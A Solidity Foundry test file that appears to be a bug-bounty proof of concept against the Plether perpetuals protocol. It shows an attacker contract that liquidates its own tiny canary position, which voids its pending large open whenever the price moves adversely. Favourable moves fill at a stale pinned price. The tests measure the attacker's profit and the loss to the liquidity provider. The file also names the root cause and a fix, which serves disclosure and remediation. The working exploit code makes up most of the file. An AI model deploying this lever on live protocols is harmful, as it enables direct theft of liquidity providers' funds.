// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

// PoC: liquidation cleanup is a price-conditional, (near-)free cancel of a pending open.
// Sibling of the confirmed Critical #97858 (lp-settlement-cancels-own-open): same impact row and same class
// (the owner decides after the pinned tick prints whether its own open fills), but a DIFFERENT root and a DIFFERENT fix.
//
//   - #97858's void path: owner moves pool cash with settleLpEpoch, the open fails the planner with SOLVENCY_EXCEEDED,
//     terminal reason PlannerRejected (7). Fix: pin pool depth / defer LP settlement.
//   - This path: the open never reaches the planner. The owner (or any keeper) liquidates a tiny same-account "canary"
//     position; liquidation cleanup fails every pending order of the account as AccountLiquidated (9) and refunds its
//     committed margin (router/OrderLiquidationHandler.sol:56-73,:100-139). No settleLpEpoch, no pool-depth change.
//     Root: the liquidation health test counts pos.margin + traderClaim + vpiReserve only (CfdEnginePlanLib.sol:1453-1461),
//     never the pending open's committed margin, so the canary is liquidatable even though the account's reserved
//     collateral dwarfs the loss. Fix: count committed pending-open margin as reachable collateral (or charge a real
//     fee when cleanup voids a pending open). #97858's depth-pinning fix leaves this untouched.
//
// Repo's own Foundry suite at a82d4fef on BasePerpTest with the DEPLOYMENT.md release parameters; only USDG (MockSettlementToken)
// and Pyth (MockPyth) are the repo's mocks, as the AC permits. Every number in the impact section is read back from the
// deployed contracts (clearinghouse balances, HousePool/Junior NAV, terminal receipts, emitted events), not computed by the test.

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {IOrderRouterAdminHost} from "@plether/perps/interfaces/IOrderRouterAdminHost.sol";
import {MockPyth} from "@plether/test-utils/MockPyth.sol";
import {IOrderRouterAccounting} from "@plether/perps/interfaces/IOrderRouterAccounting.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Vm} from "forge-std/Vm.sol";
import {console2} from "forge-std/console2.sol";

// ======================================================================= base (release config + helpers)

abstract contract LiqBase is BasePerpTest {
    uint256 internal constant PX = 1e8;
    uint64 internal constant CONF = 2e4; // 2 bps of the 1.00 price on each feed (release adverse-confidence shift applies)

    address internal constant ATTACKER = address(0xA11CE);
    address internal constant KEEPER = address(0x4B33);
    address internal constant LP_J = address(0x1117);

    uint256 internal constant WEEK_MON_10UTC = 1_728_900_000;

    // DEPLOYMENT.md release parameters (identical to the confirmed #97858 PoC).
    function _riskParams() internal pure virtual override returns (CfdTypes.RiskParams memory) {
        return CfdTypes.RiskParams({
            vpiFactor: 0.01e18,
            maxSkewRatio: 0.4e18,
            maintMarginBps: 10,
            initMarginBps: 20,
            fadMarginBps: 300,
            baseCarryBps: 500,
            minBountyAssets: 1e6,
            bountyBps: 10,
            keeperShareBps: 5000,
            protocolShareBps: 0
        });
    }

    function _initialJuniorDeposit() internal pure virtual override returns (uint256) {
        return 0;
    }

    function _initialSeniorDeposit() internal pure virtual override returns (uint256) {
        return 0;
    }

    function _initialJuniorSeedDeposit() internal pure virtual override returns (uint256) {
        return 1e6;
    }

    function _initialSeniorSeedDeposit() internal pure virtual override returns (uint256) {
        return 1e6;
    }

    function setUp() public virtual override {
        super.setUp();
        uint256 start = vm.getBlockTimestamp();
        IHousePool.PoolConfig memory poolConfig = _currentPoolConfig();
        poolConfig.maxSeniorExposureAssets = 40_000_000e6;
        poolConfig.maxSeniorShareBps = 8000;
        pool.proposePoolConfig(poolConfig);
        vm.warp(pool.poolConfigActivationTime());
        pool.finalizePoolConfig();
        IOrderRouterAdminHost.RouterConfig memory routerConfig = _routerConfig();
        routerConfig.adverseConfidenceMultiplierBps = 2500;
        routerConfig.minOpenNotionalAssets = 1000e6;
        _setRouterConfig(routerConfig);
        vm.warp(start);
        vm.roll(vm.getBlockNumber() + 1);
        // Assert the live config equals DEPLOYMENT.md (production-faithful), so the fixture cannot silently drift.
        _assertReleaseConfig();
    }

    function _assertReleaseConfig() internal view {
        (
            uint256 vpiFactor,
            uint256 maxSkewRatio,
            uint256 maintMarginBps,
            uint256 initMarginBps,
            uint256 fadMarginBps,
            uint256 baseCarryBps,
            uint256 minBountyAssets,
            uint256 bountyBps,
            ,
        ) = engine.riskParams();
        assertEq(vpiFactor, 0.01e18, "vpiFactor");
        assertEq(maxSkewRatio, 0.4e18, "maxSkewRatio");
        assertEq(maintMarginBps, 10, "maintMarginBps");
        assertEq(initMarginBps, 20, "initMarginBps");
        assertEq(fadMarginBps, 300, "fadMarginBps");
        assertEq(baseCarryBps, 500, "baseCarryBps");
        assertEq(minBountyAssets, 1e6, "minBountyAssets");
        assertEq(bountyBps, 10, "bountyBps");
        assertEq(engine.executionFeeBps(), 4, "executionFeeBps");
        assertEq(engine.settlementBufferBps(), 25, "settlementBufferBps");
        assertEq(router.minOpenNotionalAssets(), 1000e6, "minOpenNotionalAssets");
        assertEq(router.maxExecutionWindowSeconds(), 60, "maxExecutionWindowSeconds");
        assertFalse(engine.isFadWindow(), "live market, not FAD");
        assertFalse(engine.isOracleFrozen(), "live market, not frozen");
    }

    // via-IR caches block.timestamp inside one frame: read time from the cheatcode.
    function _now() internal view returns (uint256) {
        return vm.getBlockTimestamp();
    }

    function _advance(uint256 s) internal {
        vm.warp(vm.getBlockTimestamp() + s);
        vm.roll(vm.getBlockNumber() + 1);
    }

    function _warpTo(uint256 ts) internal {
        vm.warp(ts);
        vm.roll(vm.getBlockNumber() + 1);
    }

    function _tick(uint256 price, uint256 t) internal pure returns (bytes[] memory updateData) {
        int64 p = int64(uint64(price));
        MockPyth.FeedUpdate[] memory updates = new MockPyth.FeedUpdate[](2);
        updates[0] = MockPyth.FeedUpdate({id: BASE_PYTH_FEED_A, price: MockPyth.MockPrice(p, CONF, int32(-8), t, t - 1)});
        updates[1] = MockPyth.FeedUpdate({id: BASE_PYTH_FEED_B, price: MockPyth.MockPrice(p, CONF, int32(-8), t, t - 1)});
        updateData = new bytes[](1);
        updateData[0] = abi.encode(updates);
    }

    function _request(CfdTypes.Side side, uint256 size, uint256 margin, bool isClose, uint256 nonce)
        internal
        view
        returns (OrderV3Types.OrderRequest memory request)
    {
        request.clientOrderId = keccak256(abi.encode("liqcleanup", nonce));
        request.side = side;
        request.sizeDelta = size;
        request.marginDelta = margin;
        request.targetPrice = (side == CfdTypes.Side.LONG) == isClose ? type(uint256).max : 1;
        request.isClose = isClose;
        request.bounds = OrderV3Types.ExecutionBounds({
            submitBy: uint64(_now()) + uint64(router.maxExecutionWindowSeconds()),
            executionWindowSeconds: uint32(router.maxExecutionWindowSeconds()),
            allowedExecutionModes: 7,
            expectedConfigHash: router.lifecycleBook().currentExecutionConfigHash(),
            maxExecutionBountyAssets: type(uint256).max,
            maxExecutionNotionalAssets: type(uint256).max,
            maxGrossAccountDebitAssets: type(uint256).max,
            maxActionChargeAssets: type(uint256).max,
            maxExplicitFeesAssets: type(uint256).max,
            maxPostPositionSize: type(uint256).max,
            minPostSettlementBalanceAssets: 0,
            minPostPositionEquityAssets: 0,
            maxPostLeverageBps: type(uint32).max
        });
    }

    function _commitTime(uint64 id) internal view returns (uint256) {
        (IOrderRouterAccounting.PendingOrderView memory v,) = router.getPendingOrderView(id);
        return uint256(v.commitTime);
    }

    function _live(uint256 price) internal {
        bytes[] memory d = _tick(price, _now());
        vm.prank(KEEPER);
        router.updateMarkPrice(d);
    }

    function _settleBy(address caller, uint256 price) internal {
        bytes[] memory d = _tick(price, _now());
        vm.prank(caller);
        router.settleLpEpoch(d);
    }

    function _executed(OrderV3Types.ExecutionResult memory r) internal pure returns (bool) {
        return r.terminalReason == OrderV3Types.TerminalReason.Executed;
    }

    function _sizeFor(uint256 notionalAssets, uint256 price) internal pure returns (uint256) {
        return ((notionalAssets * 1e20 / price) / CfdTypes.SIZE_QUANTUM) * CfdTypes.SIZE_QUANTUM;
    }

    function _sizeOf(address account) internal view returns (uint256 size) {
        (size,,,,,,) = engine.positions(account);
    }

    function _marginOf(address account) internal view returns (uint256 margin) {
        (, margin,,,,,) = engine.positions(account);
    }

    function _reason(uint64 id) internal view returns (OrderV3Types.TerminalReason) {
        return router.lifecycleBook().terminalOutcome(id).reason;
    }

    function _status(uint64 id) internal view returns (OrderV3Types.LifecycleStatus) {
        return router.lifecycleBook().terminalOutcome(id).status;
    }

    function _usd(uint256 atoms) internal pure returns (string memory) {
        bytes memory f = bytes(vm.toString(atoms % 1e6 + 1e6));
        bytes memory frac = new bytes(6);
        for (uint256 i; i < 6; ++i) frac[i] = f[i + 1];
        return string.concat(vm.toString(atoms / 1e6), ".", string(frac));
    }

    function _usdSigned(int256 atoms) internal pure returns (string memory) {
        return atoms < 0 ? string.concat("-", _usd(uint256(-atoms))) : string.concat("+", _usd(uint256(atoms)));
    }

    function _dumpLogs(string memory step, Vm.Log[] memory logs) internal pure {
        console2.log("   raw system events of", step);
        for (uint256 i; i < logs.length; ++i) {
            console2.log("     event", i, logs[i].emitter);
            for (uint256 k; k < logs[i].topics.length; ++k) console2.logBytes32(logs[i].topics[k]);
            console2.logBytes(logs[i].data);
        }
    }
}

// ======================================================================= attacker account

interface IAcctRouter {
    function commitOrder(OrderV3Types.OrderRequest calldata request) external returns (uint64 orderId);
    function executeOrder(uint64 orderId, bytes[] calldata pythUpdateData)
        external
        payable
        returns (OrderV3Types.ExecutionResult memory result);
    function executeLiquidation(address account, bytes[] calldata pythUpdateData) external payable;
}

interface IAcctClearinghouse {
    function depositMargin(uint256 amount) external;
    function withdrawMargin(uint256 amount) external;
    function balanceAssets(address account) external view returns (uint256);
}

/// @notice An ordinary contract trading account. It never calls settleLpEpoch and never touches pool depth.
///         Its only lever is executeLiquidation(address(this)) on its own canary, which cleans up the pending open.
contract CanaryAccount {
    address internal immutable owner;
    IAcctRouter internal immutable router;
    IAcctClearinghouse internal immutable clearinghouse;
    IERC20 internal immutable usdg;

    constructor(address router_, address clearinghouse_, address usdg_) {
        owner = msg.sender;
        router = IAcctRouter(router_);
        clearinghouse = IAcctClearinghouse(clearinghouse_);
        usdg = IERC20(usdg_);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "owner");
        _;
    }

    function fund(uint256 amount) external onlyOwner {
        usdg.transferFrom(owner, address(this), amount);
        usdg.approve(address(clearinghouse), amount);
        clearinghouse.depositMargin(amount);
    }

    function commit(OrderV3Types.OrderRequest calldata request) external onlyOwner returns (uint64 orderId) {
        orderId = router.commitOrder(request);
    }

    function execute(uint64 id, bytes[] calldata pinned)
        external
        onlyOwner
        returns (OrderV3Types.ExecutionResult memory r)
    {
        r = router.executeOrder(id, pinned);
    }

    /// @dev The whole lever: liquidate this account's own canary at the moved price. Cleanup voids every pending order.
    function voidViaOwnLiquidation(bytes[] calldata live) external onlyOwner {
        router.executeLiquidation(address(this), live);
    }

    function withdrawAll() external onlyOwner {
        uint256 bal = clearinghouse.balanceAssets(address(this));
        if (bal != 0) clearinghouse.withdrawMargin(bal);
        uint256 w = usdg.balanceOf(address(this));
        if (w != 0) usdg.transfer(owner, w);
    }
}

// ======================================================================= the PoC

contract PocTest is LiqBase {
    uint256 internal constant DEPTH = 10_000_000e6; // victim LP_J Junior
    uint256 internal constant FUND = 500_000e6; // attacker trading capital
    uint256 internal constant CANARY_NOTIONAL = 1_100e6;
    uint256 internal constant T_NOTIONAL = 2_000_000e6;
    uint256 internal constant T_MARGIN = 40_000e6;
    uint256 internal constant MOVE_BP = 30;
    uint256 internal constant ROUNDS = 5;

    enum Mode {
        Attack,
        Honest,
        Baseline
    }

    struct Outcome {
        uint256 attackerWallet;
        uint256 victimValue;
        int256[ROUNDS] roundPnl;
        uint256 voids; // AccountLiquidated voids of T
        uint256 fills; // stale-pin fills of T
    }

    CanaryAccount internal acct;
    uint256 internal nonce;

    // A,F,A,A,F. In Plether a LONG gains when the basket price falls (it is short the USD-quoted basket),
    // so FAVORABLE for the LONG open = price DOWN (fill at the stale higher pin, profit), ADVERSE = price UP (the LONG
    // would lose, so the owner voids it; the canary LONG is liquidatable on the up move).
    function _favorable(uint256 k) internal pure returns (bool) {
        return k == 1 || k == 4;
    }

    function _price(bool favorable) internal pure returns (uint256) {
        return favorable ? PX - (PX * MOVE_BP) / 10_000 : PX + (PX * MOVE_BP) / 10_000;
    }

    function _commit(CfdTypes.Side side, uint256 size, uint256 margin, bool isClose) internal returns (uint64 id) {
        OrderV3Types.OrderRequest memory req = _request(side, size, margin, isClose, ++nonce);
        vm.prank(ATTACKER);
        id = acct.commit(req);
    }

    function _keeperExec(uint64 id, uint256 price) internal returns (OrderV3Types.ExecutionResult memory r) {
        bytes[] memory d = _tick(price, _commitTime(id) + 1);
        vm.prank(KEEPER);
        r = router.executeOrder(id, d);
    }

    function _ownerExec(uint64 id, uint256 price) internal returns (OrderV3Types.ExecutionResult memory r) {
        bytes[] memory d = _tick(price, _commitTime(id) + 1);
        vm.prank(ATTACKER);
        r = acct.execute(id, d);
    }

    // Smallest canary margin (0.02 USDG steps) the deployed lens previews as OK at PX.
    function _canaryMargin(uint256 size) internal view returns (uint256 m) {
        for (m = 1e6; m < 200e6; m += 2e4) {
            if (engineLens.previewOpenRevertCode(address(acct), CfdTypes.Side.LONG, size, m, PX) == 0) return m;
        }
        revert("no canary margin");
    }

    // Smallest adverse (up) move in bp at which `account` is liquidatable right now (LONG loses as price rises).
    function _liqThresholdBp(address account) internal view returns (uint256) {
        uint256 depth = pool.totalAssets();
        for (uint256 bp = 1; bp < 400; ++bp) {
            if (engineLens.isLiquidatableAt(account, PX + (PX * bp) / 10_000, depth)) return bp;
        }
        return type(uint256).max;
    }

    function _openCanary() internal returns (uint64 id) {
        uint256 size = _sizeFor(CANARY_NOTIONAL, PX);
        id = _commit(CfdTypes.Side.LONG, size, _canaryMargin(size), false);
        _advance(1);
        require(_executed(_keeperExec(id, PX)), "canary fill");
        _advance(1);
        _live(PX);
    }

    function _closeAll(uint256 price) internal {
        _live(price);
        uint64 id = _commit(CfdTypes.Side.LONG, _sizeOf(address(acct)), 0, true);
        _advance(1);
        require(_executed(_keeperExec(id, price)), "close");
    }

    // ---- setup

    function _setup() internal {
        _warpTo(WEEK_MON_10UTC);
        _fundJunior(LP_J, DEPTH);
        _advance(5);
        _live(PX);
        settlementToken.mint(ATTACKER, FUND);
        vm.prank(ATTACKER);
        acct = new CanaryAccount(address(router), address(clearinghouse), address(settlementToken));
        vm.prank(ATTACKER);
        settlementToken.approve(address(acct), FUND);
        vm.prank(ATTACKER);
        acct.fund(FUND);
    }

    // ---- one round

    function _round(uint256 k, Mode mode) internal returns (int256 pnl) {
        _advance(30); // forward-only separation between rounds; the oracle requires monotonic feed times
        _live(PX);
        if (mode == Mode.Baseline) return 0;

        uint256 w0 = clearinghouse.balanceAssets(address(acct));
        _openCanary();

        _advance(1);
        uint64 t = _commit(CfdTypes.Side.LONG, _sizeFor(T_NOTIONAL, PX), T_MARGIN, false);
        _advance(1); // commit + 1: the pinned tick exists at PX
        _advance(2); // the owner has now seen the move
        uint256 p1 = _price(_favorable(k));

        if (mode == Mode.Attack) {
            if (_favorable(k)) {
                // fill T at the stale pinned PX, then close the whole position at the better price
                require(_executed(_ownerExec(t, PX)), "favorable fill at stale pin");
                _closeAll(p1);
            } else {
                // adverse: liquidate our own canary; cleanup voids T for the forfeited bounty only
                bytes[] memory d = _tick(p1, _now());
                vm.prank(ATTACKER);
                acct.voidViaOwnLiquidation(d);
                require(_status(t) == OrderV3Types.LifecycleStatus.Failed, "T failed");
                require(_reason(t) == OrderV3Types.TerminalReason.AccountLiquidated, "T voided via liquidation cleanup");
                require(_sizeOf(address(acct)) == 0, "flat after void");
            }
        } else {
            // Honest: a keeper fills T at the pinned tick every round; the trader carries the move and closes.
            require(_executed(_keeperExec(t, PX)), "honest keeper fill");
            _closeAll(p1);
        }

        // pnl is read from clearinghouse custody; the next round's _warpTo + _live(PX) resets the mark.
        pnl = int256(clearinghouse.balanceAssets(address(acct))) - int256(w0);
    }

    // ---- one world

    function _run(Mode mode) internal returns (Outcome memory o) {
        for (uint256 k; k < ROUNDS; ++k) {
            o.roundPnl[k] = _round(k, mode);
            if (mode == Mode.Attack) {
                if (_favorable(k)) ++o.fills;
                else ++o.voids;
            }
        }
        // withdraw everything the attacker holds to its wallet, then read the victim's Junior value from system NAV
        vm.prank(ATTACKER);
        acct.withdrawAll();
        o.attackerWallet = settlementToken.balanceOf(ATTACKER);
        o.victimValue = juniorVault.convertToAssets(juniorVault.balanceOf(LP_J));
    }

    // =================================================================== tests

    /// @notice System-read proof of the ROOT (different fix): the liquidation health test ignores the pending open's
    ///         committed margin, so the 40,000 USDG reserved by T does not move the canary's liquidation threshold.
    function test_liquidation_cleanup_cancels_price_pinned_open_root_healthTestIgnoresPendingOpenMargin() public {
        _setup();
        _warpTo(((_now() / 1 hours) + 1) * 1 hours - 10 minutes);
        _live(PX);
        _openCanary();

        uint256 thrNoPending = _liqThresholdBp(address(acct));
        uint256 marginBefore = _marginOf(address(acct));

        _advance(1);
        uint64 t = _commit(CfdTypes.Side.LONG, _sizeFor(T_NOTIONAL, PX), T_MARGIN, false);
        _advance(1);
        uint256 thrWithPending = _liqThresholdBp(address(acct));

        console2.log("canary position margin (USDG atoms)      ", marginBefore);
        console2.log("T committed/reserved margin (USDG atoms) ", T_MARGIN);
        console2.log("canary liquidation threshold, no pending T (bp adverse) ", thrNoPending);
        console2.log("canary liquidation threshold, with pending T (bp adverse)", thrWithPending);
        assertGt(T_MARGIN, marginBefore * 1000, "T reserves >1000x the canary's position margin");
        assertEq(
            thrWithPending, thrNoPending, "40,000 USDG of committed pending-open margin does not move the liquidation threshold"
        );
        // T has not been voided here: it has no terminal outcome yet (status None) and its pending view still names the account.
        assertEq(uint256(_status(t)), uint256(OrderV3Types.LifecycleStatus.None), "T has no terminal outcome: still pending");
        assertEq(_pending(t).committedMarginAssets, T_MARGIN, "T is a live pending open with 40,000 USDG of committed margin reserved");
        console2.log("=> the health test (CfdEnginePlanLib.sol:1453-1461) omits the pending open's margin: that is the root");
        console2.log("=> counting it (the fix) would push the threshold past any realistic move; #97858's depth-pinning fix is unrelated");
    }

    function _pending(uint64 id) internal view returns (IOrderRouterAccounting.PendingOrderView memory v) {
        (v,) = router.getPendingOrderView(id);
    }

    /// @notice System-read proof the void travels a DIFFERENT path than #97858: terminal reason AccountLiquidated (9),
    ///         reached with no settleLpEpoch and no pool-depth change. Raw receipt + events are dumped.
    function test_liquidation_cleanup_cancels_price_pinned_open_path_voidIsAccountLiquidation_noLpSettlement() public {
        _setup();
        _warpTo(((_now() / 1 hours) + 1) * 1 hours - 10 minutes);
        _live(PX);
        _openCanary();
        _advance(1);
        uint64 t = _commit(CfdTypes.Side.LONG, _sizeFor(T_NOTIONAL, PX), T_MARGIN, false);
        _advance(3);

        uint256 depthBefore = pool.totalAssets();
        uint256 p1 = _price(false); // adverse = up
        bytes[] memory d = _tick(p1, _now());
        vm.recordLogs();
        vm.prank(ATTACKER);
        acct.voidViaOwnLiquidation(d);
        _dumpLogs("executeLiquidation(self): canary liquidated + T voided", vm.getRecordedLogs());

        OrderV3Types.TerminalOutcome memory oc = router.lifecycleBook().terminalOutcome(t);
        console2.log("T terminal status (3 = Failed)        ", uint256(oc.status));
        console2.log("T terminal reason (9 = AccountLiquidated, NOT 7 PlannerRejected)", uint256(oc.reason));
        console2.log("pool.totalAssets before / after the void", depthBefore, pool.totalAssets());
        assertEq(uint256(oc.status), uint256(OrderV3Types.LifecycleStatus.Failed), "T failed");
        assertEq(uint256(oc.reason), uint256(OrderV3Types.TerminalReason.AccountLiquidated), "void via liquidation cleanup");
        assertTrue(uint256(oc.reason) != uint256(OrderV3Types.TerminalReason.PlannerRejected), "not the #97858 planner path");
        assertEq(_sizeOf(address(acct)), 0, "account flat");
    }

    /// @notice End-to-end impact, read from system state: attacker withdraws LP funds to its wallet; victim LP down.
    function test_liquidation_cleanup_cancels_price_pinned_open_impact_attackerWithdrawsLpFundsToWallet() public {
        _setup();
        console2.log(
            string.concat(
                "setup: victim LP_J Junior ", _usd(juniorVault.convertToAssets(juniorVault.balanceOf(LP_J))),
                " USDG; attacker trading capital ", _usd(FUND), " USDG"
            )
        );

        uint256 snap = vm.snapshotState();
        Outcome memory a = _run(Mode.Attack);
        vm.revertToState(snap);
        snap = vm.snapshotState();
        Outcome memory h = _run(Mode.Honest);
        vm.revertToState(snap);
        Outcome memory b = _run(Mode.Baseline);

        int256 attackerNet = int256(a.attackerWallet) - int256(FUND);
        int256 honestNet = int256(h.attackerWallet) - int256(FUND);
        int256 victimVsBaseline = int256(a.victimValue) - int256(b.victimValue);
        int256 victimVsHonest = int256(a.victimValue) - int256(h.victimValue);

        // every adverse round was voided for free via liquidation cleanup; the two favorable rounds filled at the stale pin
        assertEq(a.voids, 3, "3 adverse rounds voided as AccountLiquidated");
        assertEq(a.fills, 2, "2 favorable rounds filled at the stale pin");
        assertApproxEqAbs(b.attackerWallet, FUND, 10, "baseline: attacker capital returns unchanged");
        assertGt(attackerNet, 0, "ATTACK: attacker ends with more USDG in its wallet");
        assertLt(honestNet, 0, "HONEST: the same orders without the lever lose");
        assertLt(victimVsBaseline, 0, "victim LP_J Junior is worth less than with no attacker");

        console2.log("");
        console2.log("                               before            after             delta");
        console2.log(
            string.concat("  ATTACKER wallet            ", _pad(_usd(FUND)), _pad(_usd(a.attackerWallet)), _usdSigned(attackerNet))
        );
        console2.log(
            string.concat("  VICTIM LP_J Junior value   ", _pad(_usd(b.victimValue)), _pad(_usd(a.victimValue)), _usdSigned(victimVsBaseline))
        );
        console2.log("  (VICTIM before = its Junior value in the no-attacker baseline over the same hours)");
        console2.log("");
        console2.log("IMPACT row: Direct theft of any user funds, whether at-rest or in-motion, other than unclaimed yield (Critical)");
        console2.log(string.concat("IMPACT attacker net withdrawn to its wallet over ", vm.toString(ROUNDS), " rounds: ", _usdSigned(attackerNet), " USDG"));
        console2.log(string.concat("IMPACT victim LP_J Junior vs the no-attacker baseline: ", _usdSigned(victimVsBaseline), " USDG; vs the honest control: ", _usdSigned(victimVsHonest), " USDG"));
        console2.log(string.concat("IMPACT the same 5 orders without the lever (honest control): ", _usdSigned(honestNet), " USDG"));
        for (uint256 k; k < ROUNDS; ++k) {
            console2.log(
                string.concat(
                    "  round ", vm.toString(k + 1), _favorable(k) ? " favorable: fill at stale pin, P&L " : " adverse: void via liquidation, P&L ",
                    _usdSigned(a.roundPnl[k])
                )
            );
        }
    }

    function _pad(string memory s) internal pure returns (string memory) {
        bytes memory b = bytes(s);
        if (b.length >= 18) return string.concat(s, "  ");
        bytes memory out = new bytes(18);
        for (uint256 i; i < 18; ++i) out[i] = i < b.length ? b[i] : bytes1(" ");
        return string(out);
    }
}
